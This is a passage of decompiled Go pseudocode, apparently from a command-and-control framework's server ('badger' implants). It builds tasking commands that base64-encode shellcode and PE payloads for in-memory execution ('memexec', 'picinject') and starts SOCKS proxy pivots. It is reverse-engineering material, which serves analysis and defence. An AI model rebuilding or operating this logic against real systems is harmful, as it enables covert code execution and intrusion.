                      v359 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v358, v995, 3);
                      v1176 = main.convert_shellcode(*v359, v359[1], v359[2], 0);
                      runtime.concatstring4(
                        0,
                        sX48X83Xe4Xf0.str,
                        sX48X83Xe4Xf0.len,
                        v858,
                        v684,
                        v906,
                        v755,
                        v1176._0,
                        v1176._1);
                    }
                    else
                    {
                      v356 = (_QWORD *)runtime.mapaccess1_faststr(
                                         &`RTYPE_map[string]map[string][]uint8`,
                                         qword_B59158,
                                         "stage_core_wait",
                                         15);
                      v357 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v356, v995, 3);
                      v1175 = main.convert_shellcode(*v357, v357[1], v357[2], 0);
                      runtime.concatstring4(
                        0,
                        sX48X83Xe4Xf0.str,
                        sX48X83Xe4Xf0.len,
                        v858,
                        v684,
                        v906,
                        v755,
                        v1175._0,
                        v1175._1);
                    }
                  }
                  strings.Replace(2, 0, v355, &unk_84BFF9, 0, -1);
                  v1275 = runtime.stringtoslicebyte(v822);
                  v688 = v1275._2;
                  v861 = v1275._0;
                  v361 = `encoding/hex.Decode`(v1275._0, v1275._1, v360, v688, v688);
                  if ( v688 < v361 )
                    runtime.panicSliceAcap(v361, v363, v361);
                  if ( v363 != 0 )
                  {
                    v654 = 0;
                    v953._0 = "(err - PE file not supported 2)";
                    v953._1 = 31;
                    runtime.deferreturn(
                      (unsigned int)"(err - PE file not supported 2)",
                      v363,
                      v362,
                      v364,
                      v365,
                      v366,
                      v367,
                      v368,
                      v369);
                    result._0 = v654;
                    result._2 = v953._1;
                    result._1 = v953._0;
                    return result;
                  }
                  v1177 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v861, v361, v688);
                  v1178 = runtime.concatstring2(0, "picinject ", 10, v1177._0, v1177._1);
                  v332 = (uint8 *)v1178._0;
                  v331 = v1178._1;
                }
                else
                {
                  v331 = v819;
                  v332 = v952;
                }
                v819 = v331;
                v952 = v332;
                if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, *v865, v865[1])._1 != 0 )
                {
                  v370 = v865;
                  v345 = v865[1];
                  if ( v345 == 9
                    && (v371 = *v865, v349 = 1701999472, *(_QWORD *)*v865 == 0x63656C6665727370LL)
                    && *(_BYTE *)(v371 + 8) == 116 )
                  {
                    v1179 = runtime.concatstring2(0, v371, 9, &unk_910A68, 1);
                    v637 = (char *)v1179._0;
                    v346 = v1179._1;
                    v370 = v865;
                  }
                  else
                  {
                    v346 = 6;
                    v637 = "loadr ";
                  }
                  v348 = v997;
                  if ( v997 != 3 )
                    goto LABEL_1022;
                  v819 = v346;
                  v952 = (uint8 *)v637;
                  v349 = v995;
                  if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                  {
                    v372 = (_QWORD *)runtime.mapaccess1_faststr(
                                       &`RTYPE_map[string]map[string][]uint8`,
                                       qword_B59148,
                                       *v370,
                                       v370[1]);
                    v373 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v372, &unk_84C11D, 3);
                    v1180 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, *v373, v373[1], v373[2]);
                    v638 = v1180._0;
                    v639 = v1180._1;
                  }
                  else
                  {
                    if ( *(_WORD *)v995 != 13944 || *(_BYTE *)(v995 + 2) != 52 )
                      goto LABEL_1022;
                    v374 = (_QWORD *)runtime.mapaccess1_faststr(
                                       &`RTYPE_map[string]map[string][]uint8`,
                                       qword_B59148,
                                       *v370,
                                       v370[1]);
                    v375 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v374, &unk_84C120, 3);
                    v1181 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, *v375, v375[1], v375[2]);
                    v638 = v1181._0;
                    v639 = v1181._1;
                  }
                  v1182 = runtime.concatstring2(0, v952, v819, v638, v639);
                  v640 = (uint8 *)v1182._0;
                  v641 = v1182._1;
                  if ( v692 > 1 )
                  {
                    v791 = v1182._1;
                    v931 = v1182._0;
                    v1183 = strings.Join(
                              (char *)v865 + (((1 - (__int64)v693) >> 63) & 0x10),
                              v692 - 1,
                              v693 - 1,
                              &unk_910A68,
                              1);
                    v1184 = runtime.concatstring3(0, v931, v791, &unk_910A68, 1, v1183._0, v1183._1);
                    v640 = (uint8 *)v1184._0;
                    v641 = v1184._1;
                  }
                }
                else
                {
                  v641 = v819;
                  v640 = v952;
                }
                v819 = v641;
                v952 = v640;
                LOBYTE(v346) = runtime.mapaccess2_faststr(
                                 &`RTYPE_map[string]map[string][]uint8`,
                                 qword_B59160,
                                 *v865,
                                 v865[1])._1;
                if ( (_BYTE)v346 == 0 )
                {
                  v386 = v819;
                  v387 = v952;
                  v644 = v865;
                  v645 = v692;
LABEL_951:
                  v692 = v645;
                  v865 = v644;
                  v1277 = strings.genSplit(v387, v386, &unk_910A68, 1, 0, -1);
                  if ( v1277._1 == 0 )
                    runtime.panicIndex(0, 0, 0);
                  v927 = (void **)v1277._0;
                  v787 = v1277._2;
                  v786 = v1277._1;
                  v1189 = runtime.mapaccess2_faststr(
                            &`RTYPE_map[string][]uint8`,
                            qword_B591D8,
                            *(_QWORD *)v1277._0,
                            *(_QWORD *)(v1277._0 + 8LL));
                  if ( v1189._1 != 0 )
                  {
                    v1190 = runtime.slicebytetostring(0, *(_QWORD *)v1189._0, *(_QWORD *)(v1189._0 + 8LL));
                    v388 = v927;
                    v927[1] = (void *)v1190._1;
                    if ( dword_B89DB0 != 0 )
                    {
                      v389 = runtime.gcWriteBarrier2();
                      *v389 = (void *)v1190._0;
                      v389[1] = *v388;
                    }
                    *v388 = (void *)v1190._0;
                  }
                  else
                  {
                    v388 = v927;
                  }
                  v1191 = strings.Join(v388, v786, v787, &unk_910A68, 1);
                  v646 = (uint8 *)v1191._0;
                  v647 = v1191._1;
                  if ( v655 != 0 )
                  {
                    v1192 = runtime.concatstring2(0, v846, v674, v1191._0, v1191._1);
                    v1278 = strings.genSplit(v1192._0, v1192._1, &unk_910A68, 1, 0, -1);
                    if ( v1278._1 == 0 )
                      runtime.panicIndex(0, 0, 0);
                    v841 = (void **)v1278._0;
                    v667 = v1278._2;
                    v665 = v1278._1;
                    v1193 = runtime.mapaccess2_faststr(
                              &`RTYPE_map[string][]uint8`,
                              qword_B591D8,
                              *(_QWORD *)v1278._0,
                              *(_QWORD *)(v1278._0 + 8LL));
                    if ( v1193._1 != 0 )
                    {
                      v1194 = runtime.slicebytetostring(0, *(_QWORD *)v1193._0, *(_QWORD *)(v1193._0 + 8LL));
                      v390 = v841;
                      v841[1] = (void *)v1194._1;
                      if ( dword_B89DB0 != 0 )
                      {
                        v391 = runtime.gcWriteBarrier2();
                        *v391 = (void *)v1194._0;
                        v391[1] = *v390;
                      }
                      *v390 = (void *)v1194._0;
                    }
                    else
                    {
                      v390 = v841;
                    }
                    v1195 = strings.Join(v390, v665, v667, &unk_910A68, 1);
                    v646 = (uint8 *)v1195._0;
                    v647 = v1195._1;
                  }
                  v819 = v647;
                  v952 = v646;
                  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                    `sync.(*Mutex).lockSlow`(&stru_B898E8);
                  v392 = (__int64 *)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B590C0, v987, v989);
                  v17 = (char *)v392[2];
                  v393 = v392[1] + 1;
                  v394 = (char *)*v392;
                  if ( (unsigned __int64)v17 < v393 )
                  {
                    v929 = v392;
                    v395 = runtime.growslice(1, &RTYPE_string);
                    v396 = v929;
                    v929[2] = v397;
                    if ( dword_B89DB0 != 0 )
                    {
                      v398 = runtime.gcWriteBarrier2();
                      *v398 = (void *)v395;
                      v398[1] = (void *)*v396;
                    }
                    *v396 = v395;
                    v17 = (char *)v395;
                    v392 = v396;
                    v394 = v17;
                  }
                  v392[1] = v393;
                  *(_QWORD *)&v394[16 * v393 - 8] = v819;
                  v399 = 16 * (v393 - 1);
                  if ( dword_B89DB0 != 0 )
                  {
                    v401 = runtime.gcWriteBarrier2();
                    v400 = v952;
                    *v401 = v952;
                    v401[1] = *(void **)&v394[v399];
                  }
                  else
                  {
                    v400 = v952;
                  }
                  *(_QWORD *)&v394[v399] = v400;
                  v29 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                  if ( (_DWORD)v29 != 0 )
                    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v29);
                  LODWORD(v109) = v692;
                  if ( v692 == 0 )
                    runtime.panicIndex(0, v29, 0);
                  v402 = v865;
                  if ( v865[1] != 8 )
                  {
                    v406 = 1;
                    goto LABEL_984;
                  }
                  if ( *(_QWORD *)*v865 != 0x74726F706D697370LL )
                  {
                    v406 = 1;
                    goto LABEL_984;
                  }
                  if ( v692 > 1 )
                  {
                    v673 = v865[3];
                    v845 = v865[2];
                    v962 = 0;
                    v963 = 0;
                    v964 = 0;
                    v403 = runtime.convTstring(v983, v985);
                    *(_QWORD *)&v962 = &RTYPE_string;
                    *((_QWORD *)&v962 + 1) = v403;
                    v404 = runtime.convTstring(*v865, v865[1]);
                    *(_QWORD *)&v963 = &RTYPE_string;
                    *((_QWORD *)&v963 + 1) = v404;
                    v405 = runtime.convTstring(v845, v673);
                    *(_QWORD *)&v964 = &RTYPE_string;
                    *((_QWORD *)&v964 + 1) = v405;
                    v1196 = fmt.Sprintf("[input] %s => %s %s", 19, &v962, 3, 3);
                    main.badger_logger(v1196._0, v1196._1, v987, v989, 1);
                    v402 = v865;
                    v406 = 0;
LABEL_984:
                    v407 = v402[1];
                    v408 = *v402;
                    if ( v407 == 12 && *(_QWORD *)v408 == 0x6F72705F74697865LL && *(_DWORD *)(v408 + 8) == 1936942435
                      || v407 == 11
                      && *(_QWORD *)v408 == 0x7268745F74697865LL
                      && *(_WORD *)(v408 + 8) == 24933
                      && *(_BYTE *)(v408 + 10) == 100 )
                    {
                      v660 = v406;
                      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                        `sync.(*Mutex).lockSlow`(&stru_B898E8);
                      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v987, v989)._1 != 0 )
                      {
                        v409 = (_QWORD *)runtime.mapaccess1_faststr(
                                           &`RTYPE_map[string]interface {}`,
                                           qword_B590B0,
                                           v987,
                                           v989);
                        if ( (RTYPE *)*v409 != &`RTYPE_map[string]interface {}` )
                          runtime.panicdottypeE(*v409, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                        v410 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v409[1], "dead", 4);
                        *v410 = &RTYPE_bool;
                        if ( dword_B89DB0 != 0 )
                        {
                          v411 = (void *)v410[1];
                          *runtime.gcWriteBarrier1() = v411;
                        }
                        v410[1] = &unk_B2D6C8;
                      }
                      v412 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                      if ( (_DWORD)v412 != 0 )
                        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v412);
                      v406 = v660;
                      v402 = v865;
                    }
                    if ( v406 != 0 )
                    {
                      v413 = v785;
                      if ( v785 >= 13 )
                      {
                        v414 = runtime.memequal(v926, "sockstcp_init", 13);
                        v413 = v785;
                        v402 = v865;
                      }
                      else
                      {
                        v414 = 0;
                      }
                      if ( v414 != 0 )
                      {
                        v415 = 0;
                      }
                      else
                      {
                        if ( v413 >= 13 )
                        {
                          v416 = runtime.memequal(v926, "socksudp_init", 13);
                          v413 = v785;
                          v402 = v865;
                        }
                        else
                        {
                          v416 = 0;
                        }
                        v415 = v416 ^ 1;
                      }
                      if ( v415 != 0 )
                      {
                        if ( v413 >= 14 )
                        {
                          v417 = runtime.memequal(v926, "sockettcp_send", 14);
                          v413 = v785;
                          v402 = v865;
                        }
                        else
                        {
                          v417 = 0;
                        }
                        v418 = v417 ^ 1;
                      }
                      else
                      {
                        v418 = 0;
                      }
                      if ( v418 != 0 )
                      {
                        v960 = 0;
                        v961 = 0;
                        v419 = runtime.convTstring(v983, v985);
                        *(_QWORD *)&v960 = &RTYPE_string;
                        *((_QWORD *)&v960 + 1) = v419;
                        v420 = runtime.convTstring(v926, v785);
                        *(_QWORD *)&v961 = &RTYPE_string;
                        *((_QWORD *)&v961 + 1) = v420;
                        v1197 = fmt.Sprintf("[input] %s => %s", 16, &v960, 2, 2);
                        main.badger_logger(v1197._0, v1197._1, v987, v989, 1);
                        v413 = v785;
                        v402 = v865;
                      }
                    }
                    else
                    {
                      v413 = v785;
                    }
                    v421 = main.AddUserActivity(v926, v413, (__int64)v987, v989, *v402, v402[1], v983, v985);
                    v654 = 1;
                    v953 = 0;
                    runtime.deferreturn(v421, v423, v422, v424, v425, v426, v427, v428, v429);
                    result._0 = v654;
                    result._2 = v953._1;
                    result._1 = v953._0;
                    return result;
                  }
LABEL_981:
                  v654 = 0;
                  v953._0 = "(err - Invalid Command)";
                  v953._1 = 23;
                  runtime.deferreturn(
                    (unsigned int)"(err - Invalid Command)",
                    v29,
                    (_DWORD)v17,
                    v22,
                    (_DWORD)v25,
                    (_DWORD)v18,
                    v107,
                    v108,
                    v109);
                  result._0 = v654;
                  result._2 = v953._1;
                  result._1 = v953._0;
                  return result;
                }
                if ( v997 == 3 )
                {
                  v348 = v995;
                  if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
                  {
                    v376 = (_QWORD *)runtime.mapaccess1_faststr(
                                       &`RTYPE_map[string]map[string][]uint8`,
                                       qword_B59160,
                                       *v865,
                                       v865[1]);
                    v377 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v376, &unk_84C11D, 3);
                    v378 = *v377;
                    v379 = v377[1];
                    v380 = v377[2];
                    goto LABEL_942;
                  }
                  if ( *(_WORD *)v995 == 13944 && *(_BYTE *)(v995 + 2) == 52 )
                  {
                    v381 = (_QWORD *)runtime.mapaccess1_faststr(
                                       &`RTYPE_map[string]map[string][]uint8`,
                                       qword_B59160,
                                       *v865,
                                       v865[1]);
                    v382 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v381, &unk_84C120, 3);
                    v378 = *v382;
                    v379 = v382[1];
                    v380 = v382[2];
LABEL_942:
                    v760 = v380;
                    v759 = v379;
                    v910 = v378;
                    qmemcpy(v662, "Mingw", sizeof(v662));
                    if ( bytes.Index(v662, 5, v378, v380, 5) == -1
                      && (qmemcpy(v661, "mingw", sizeof(v661)), bytes.Index(v661, 5, v383, v760, 5) == -1) )
                    {
                      v384 = 14;
                      v385 = "memexec_clang ";
                    }
                    else
                    {
                      v384 = 8;
                      v385 = "memexec ";
                    }
                    v952 = (uint8 *)v385;
                    v819 = v384;
                    v1185 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v910, v759, v760);
                    v1186 = runtime.concatstring2(0, v952, v819, v1185._0, v1185._1);
                    v642 = (uint8 *)v1186._0;
                    v643 = v1186._1;
                    if ( v692 > 1 )
                    {
                      v790 = v1186._1;
                      v930 = v1186._0;
                      v1187 = strings.Join(
                                (char *)v865 + (((1 - (__int64)v693) >> 63) & 0x10),
                                v692 - 1,
                                v693 - 1,
                                &unk_910A68,
                                1);
                      v1188 = runtime.concatstring3(0, v930, v790, &unk_910A68, 1, v1187._0, v1187._1);
                      v642 = (uint8 *)v1188._0;
                      v643 = v1188._1;
                    }
                    v704 = v643;
                    v870 = v642;
                    v1276 = strings.genSplit(v642, v643, &unk_910A68, 1, 0, -1);
                    v644 = (_QWORD *)v1276._0;
                    v645 = v1276._1;
                    v386 = v704;
                    v387 = v870;
                    goto LABEL_951;
                  }
                }
LABEL_1022:
                v654 = 0;
                v953._0 = "(err - PE file not supported 1)";
                v953._1 = 31;
                runtime.deferreturn(
                  (unsigned int)"(err - PE file not supported 1)",
                  v346,
                  v345,
                  v347,
                  v348,
                  v349,
                  v350,
                  v351,
                  v352);
                result._0 = v654;
                result._2 = v953._1;
                result._1 = v953._0;
                return result;
              }
            }
LABEL_1223:
            v654 = 0;
            v953._0 = "(err - Unsupported Architecture)";
            v953._1 = 32;
            runtime.deferreturn(
              (unsigned int)"(err - Unsupported Architecture)",
              tab,
              data,
              v150,
              v151,
              v152,
              v153,
              v154,
              v155);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v1148 = strings.Join(v581 + 2, v29 - 1, v17 - 1, &unk_910A68, 1);
          v615 = v1148._0;
          v616 = v1148._1;
          if ( v1148._1 != 0 )
          {
            v848 = v1148._0;
            v675 = v1148._1;
            if ( (unsigned __int8)runtime.memequal(v1148._1 + v1148._0 - 1LL, &unk_910A90, 1) != 0 )
            {
LABEL_829:
              v1262 = runtime.stringtoslicebyte(0);
              v1305 = main.Utf8toUtf16(v1262._0, v1262._1, v1262._2);
              if ( v1305._0 == 0 )
              {
                v654 = 0;
                v953._0 = "(err - encoding path)";
                v953._1 = 21;
                runtime.deferreturn(
                  (unsigned int)"(err - encoding path)",
                  v1305._1,
                  v1305._2,
                  v1305._3,
                  v1305._4,
                  v1305._5,
                  v1305._6,
                  v1305._7,
                  v1305._8);
                result._0 = v654;
                result._2 = v953._1;
                result._1 = v953._0;
                return result;
              }
              v1149 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1305._0, v1305._1, v1305._2);
              v1150 = runtime.concatstring2(0, &unk_84C132, 3, v1149._0, v1149._1);
              v875 = (const char *)v1150._0;
              v709 = v1150._1;
              v1263 = strings.genSplit(v1150._0, v1150._1, &unk_910A68, 1, 0, -1);
              v581 = (_QWORD *)v1263._0;
              v29 = v1263._1;
              v17 = (char *)v1263._2;
              v22 = v785;
              v18 = v926;
              v40 = v709;
              v25 = v875;
              goto LABEL_832;
            }
            v615 = v848;
            v616 = v675;
          }
          runtime.concatstring2(0, v615, v616, &unk_910A90, 1);
          goto LABEL_829;
        }
LABEL_789:
        v654 = 0;
        v953._0 = "(err - invalid params)";
        v953._1 = 22;
        runtime.deferreturn((unsigned int)"(err - invalid params)", v605, v606, v607, v608, v609, v610, v611, v612);
        result._0 = v654;
        result._2 = v953._1;
        result._1 = v953._0;
        return result;
      }
      if ( (unsigned __int64)v29 <= 1 )
        runtime.panicIndex(1, v29, 1);
      v280 = v581[3];
      v281 = v581[2];
      if ( v280 == 4 )
      {
        switch ( *(_DWORD *)v281 )
        {
          case 0x6D6C6B68:
          case 0x4D4C4B48:
            v581[3] = 1;
            if ( dword_B89DB0 != 0 )
            {
              v282 = (void *)v581[2];
              *runtime.gcWriteBarrier1() = v282;
            }
            v581[2] = &unk_90EFF8;
LABEL_748:
            v801 = v17;
            v800 = v29;
            v1131 = strings.Join(v581, v29, v17, &unk_910A68, 1);
            v17 = v801;
            v22 = v785;
            v18 = v926;
            v40 = v1131._1;
            v25 = (const char *)v1131._0;
            v581 = v865;
            v29 = v800;
            goto LABEL_749;
          case 0x75636B68:
          case 0x55434B48:
            v581[3] = 1;
            if ( dword_B89DB0 != 0 )
            {
              v283 = (void *)v581[2];
              *runtime.gcWriteBarrier1() = v283;
            }
            v581[2] = &unk_90F000;
            goto LABEL_748;
          case 0x746F6F72:
          case 0x544F4F52:
            v581[3] = 1;
            if ( dword_B89DB0 != 0 )
            {
              v284 = (void *)v581[2];
              *runtime.gcWriteBarrier1() = v284;
            }
            v581[2] = L"3";
            goto LABEL_748;
          default:
            break;
        }
      }
      if ( v280 == 6
        && (*(_DWORD *)v281 == 1718513507 && *(_WORD *)(v281 + 4) == 26473
         || *(_DWORD *)v281 == 1179537219 && *(_WORD *)(v281 + 4) == 18249) )
      {
        v581[3] = 1;
        if ( dword_B89DB0 != 0 )
        {
          v285 = (void *)v581[2];
          *runtime.gcWriteBarrier1() = v285;
        }
        v581[2] = &unk_90F008;
      }
      else if ( v280 == 5
             && (*(_DWORD *)v281 == 1919251317 && *(_BYTE *)(v281 + 4) == 115
              || *(_DWORD *)v281 == 1380275029 && *(_BYTE *)(v281 + 4) == 83) )
      {
        v581[3] = 1;
        if ( dword_B89DB0 != 0 )
        {
          v286 = (void *)v581[2];
          *runtime.gcWriteBarrier1() = v286;
        }
        v581[2] = L"5";
      }
      goto LABEL_748;
    }
    if ( (unsigned __int64)v29 <= 1 )
      runtime.panicIndex(1, v29, 1);
    v250 = v581[3];
    v251 = v581[2];
    if ( v250 == 5 && *(_DWORD *)v251 == 1919251317 && *(_BYTE *)(v251 + 4) == 115 )
    {
      v581[3] = 1;
      if ( dword_B89DB0 != 0 )
      {
        v252 = (void *)v581[2];
        *runtime.gcWriteBarrier1() = v252;
      }
      v581[2] = &unk_90F018;
    }
    else
    {
      if ( v250 != 4 || *(_DWORD *)v251 != 1919251317 )
      {
        if ( v250 == 6 )
        {
          if ( *(_DWORD *)v251 == 1970238055 )
          {
            if ( *(_WORD *)(v251 + 4) == 29552 )
            {
              v581[3] = 1;
              if ( dword_B89DB0 != 0 )
              {
                v254 = (void *)v581[2];
                *runtime.gcWriteBarrier1() = v254;
              }
              v581[2] = &unk_84BFB8;
              goto LABEL_677;
            }
            v255 = false;
          }
          else
          {
            v255 = false;
          }
        }
        else
        {
          v255 = v250 == 5;
        }
        if ( v255 && *(_DWORD *)v251 == 1970238055 && *(_BYTE *)(v251 + 4) == 112 )
        {
          v581[3] = 1;
          if ( dword_B89DB0 != 0 )
          {
            v256 = (void *)v581[2];
            *runtime.gcWriteBarrier1() = v256;
          }
          v581[2] = &unk_84BFB9;
        }
        goto LABEL_677;
      }
      v581[3] = 1;
      if ( dword_B89DB0 != 0 )
      {
        v253 = (void *)v581[2];
        *runtime.gcWriteBarrier1() = v253;
      }
      v581[2] = &unk_90F020;
    }
LABEL_677:
    v1126 = strings.Join(v581, v29, v17, &unk_910A68, 1);
    v17 = v693;
    v22 = v785;
    v18 = v926;
    v107 = v655;
    LODWORD(v109) = v846;
    v40 = v1126._1;
    v25 = (const char *)v1126._0;
    v581 = v865;
    v29 = v692;
    goto LABEL_678;
  }
  v803 = v40;
  v939 = v25;
  if ( v29 == 3 )
  {
    if ( (v233 = v581[3], v234 = (_WORD *)v581[2], v233 == 2) && *v234 == 24884 || v233 == 1 && *(_BYTE *)v234 == 53 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898F0);
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59110, v987, v989)._1 == 0 )
      {
        memset(v971, 0, sizeof(v971));
        runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59110, v971);
LABEL_1099:
        if ( v971[0] != 0 )
        {
          v459 = *(_QWORD *)v971[0];
          if ( *(RTYPE **)v971[1] != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v971[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v778 = *(_QWORD *)(v971[0] + 8LL);
          v921 = v459;
          v460 = *(_QWORD *)(v971[1] + 8LL);
          memset(v970, 0, sizeof(v970));
          runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v460, v970);
          for ( i = v865; ; i = v865 )
          {
            if ( v970[0] == 0 )
            {
              runtime.mapiternext(v971);
              goto LABEL_1099;
            }
            if ( *(_QWORD *)(v970[0] + 8LL) == 10 )
            {
              if ( **(_QWORD **)v970[0] == 0x6F705F736B636F73LL )
              {
                if ( *(_WORD *)(*(_QWORD *)v970[0] + 8LL) == 29810 )
                {
                  if ( *(RTYPE **)v970[1] != &RTYPE_string )
                    runtime.panicdottypeE(*(_QWORD *)v970[1], &RTYPE_string, &`RTYPE_interface {}`);
                  v467 = *(_QWORD **)(v970[1] + 8LL);
                  v468 = v467[1];
                  v469 = i[3] == v468 ? runtime.memequal(*v467, i[2], v468) : 0;
                }
                else
                {
                  v469 = 0;
                }
              }
              else
              {
                v469 = 0;
              }
            }
            else
            {
              v469 = 0;
            }
            if ( v469 != 0 )
              break;
            runtime.mapiternext(v970);
          }
          v470 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
          if ( (_DWORD)v470 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898F0, v470);
          v1202 = runtime.concatstring3(
                    0,
                    "(err - this port is already used for socks by '",
                    47,
                    v921,
                    v778,
                    &unk_84BFFF,
                    2);
          v654 = 0;
          v953 = v1202;
          runtime.deferreturn(v1202._0, v1202._1, v471, v472, v473, v474, v475, v476, v477);
          result._0 = v654;
          result._2 = v953._1;
          result._1 = v953._0;
          return result;
        }
        v462 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
        if ( (_DWORD)v462 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898F0, v462);
        v819 = v865[3];
        v952 = (uint8 *)v865[2];
        v948 = (uint8 *)v865[4];
        v818 = v865[5];
        v1002 = ($FAF8C44C7A05EE7126AC0D3975D1711A *)runtime.newobject(&RTYPE_$FAF8C44C7A05EE7126AC0D3975D1711A);
        v1002->.F = (uintptr)main.parse_bgr_cmd.func11;
        v1002->.autotmp_508.len = v989;
        if ( dword_B89DB0 != 0 )
          *runtime.gcWriteBarrier1() = v987;
        v1002->.autotmp_508.str = (uint8 *)v987;
        v1002->.autotmp_509.len = v819;
        if ( dword_B89DB0 != 0 )
        {
          v464 = runtime.gcWriteBarrier1();
          v463 = v952;
          *v464 = v952;
        }
        else
        {
          v463 = v952;
        }
        v1002->.autotmp_509.str = v463;
        v1002->.autotmp_510.len = v818;
        if ( dword_B89DB0 != 0 )
        {
          v466 = runtime.gcWriteBarrier1();
          v465 = v948;
          *v466 = v948;
        }
        else
        {
          v465 = v948;
        }
        v1002->.autotmp_510.str = v465;
        runtime.newproc(v1002);
        goto LABEL_1079;
      }
      v241 = &stru_B898F0;
      v242 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
      if ( (_DWORD)v242 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898F0, v242);
LABEL_626:
      v654 = 0;
      v953._0 = "(err - socks is already running)";
      v953._1 = 32;
      runtime.deferreturn(
        (unsigned int)"(err - socks is already running)",
        v242,
        (_DWORD)v241,
        v235,
        v236,
        v237,
        v238,
        v239,
        v240);
      result._0 = v654;
      result._2 = v953._1;
      result._1 = v953._0;
      return result;
    }
  }
  if ( v29 != 5 || v581[3] != 1 || *(_BYTE *)v581[2] != 53 )
  {
    v654 = 0;
    v953._0 = "err - Invalid commandline option";
    v953._1 = 32;
    runtime.deferreturn(
      (unsigned int)"err - Invalid commandline option",
      v29,
      (_DWORD)v17,
      v22,
      (_DWORD)v25,
      (_DWORD)v18,
      v107,
      v108,
      v109);
    result._0 = v654;
    result._2 = v953._1;
    result._1 = v953._0;
    return result;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898F0);
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59110, v987, v989)._1 != 0 )
  {
    v241 = &stru_B898F0;
    v242 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
    if ( (_DWORD)v242 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898F0, v242);
    goto LABEL_626;
  }
  memset(v971, 0, sizeof(v971));
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59110, v971);
LABEL_1059:
  if ( v971[0] == 0 )
  {
    v439 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
    if ( (_DWORD)v439 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898F0, v439);
    v819 = v865[3];
    v952 = (uint8 *)v865[2];
    v948 = (uint8 *)v865[4];
    v818 = v865[5];
    v945 = (uint8 *)v865[6];
    v817 = v865[7];
    v943 = (uint8 *)v865[8];
    v816 = v865[9];
    v1001 = ($BFC17A1410E9F94326BAB5EDAB1A2D7C *)runtime.newobject(&RTYPE_$BFC17A1410E9F94326BAB5EDAB1A2D7C);
    v1001->.F = (uintptr)main.parse_bgr_cmd.func12;
    v1001->.autotmp_511.len = v989;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v987;
    v1001->.autotmp_511.str = (uint8 *)v987;
    v1001->.autotmp_512.len = v819;
    if ( dword_B89DB0 != 0 )
    {
      v441 = runtime.gcWriteBarrier1();
      v440 = v952;
      *v441 = v952;
    }
    else
    {
      v440 = v952;
    }
    v1001->.autotmp_512.str = v440;
    v1001->.autotmp_513.len = v818;
    if ( dword_B89DB0 != 0 )
    {
      v443 = runtime.gcWriteBarrier1();
      v442 = v948;
      *v443 = v948;
    }
    else
    {
      v442 = v948;
    }
    v1001->.autotmp_513.str = v442;
    v1001->.autotmp_514.len = v817;
    if ( dword_B89DB0 != 0 )
    {
      v445 = runtime.gcWriteBarrier1();
      v444 = v945;
      *v445 = v945;
    }
    else
    {
      v444 = v945;
    }
    v1001->.autotmp_514.str = v444;
    v1001->.autotmp_515.len = v816;
    if ( dword_B89DB0 != 0 )
    {
      v447 = runtime.gcWriteBarrier1();
      v446 = v943;
      *v447 = v943;
    }
    else
    {
      v446 = v943;
    }
    v1001->.autotmp_515.str = v446;
    runtime.newproc(v1001);
LABEL_1079:
    v581 = v865;
    v17 = v693;
    v40 = v803;
    v29 = v692;
    v25 = v939;
    v22 = v785;
    v18 = v926;
    v107 = v655;
    LODWORD(v109) = v846;
    goto LABEL_638;
  }
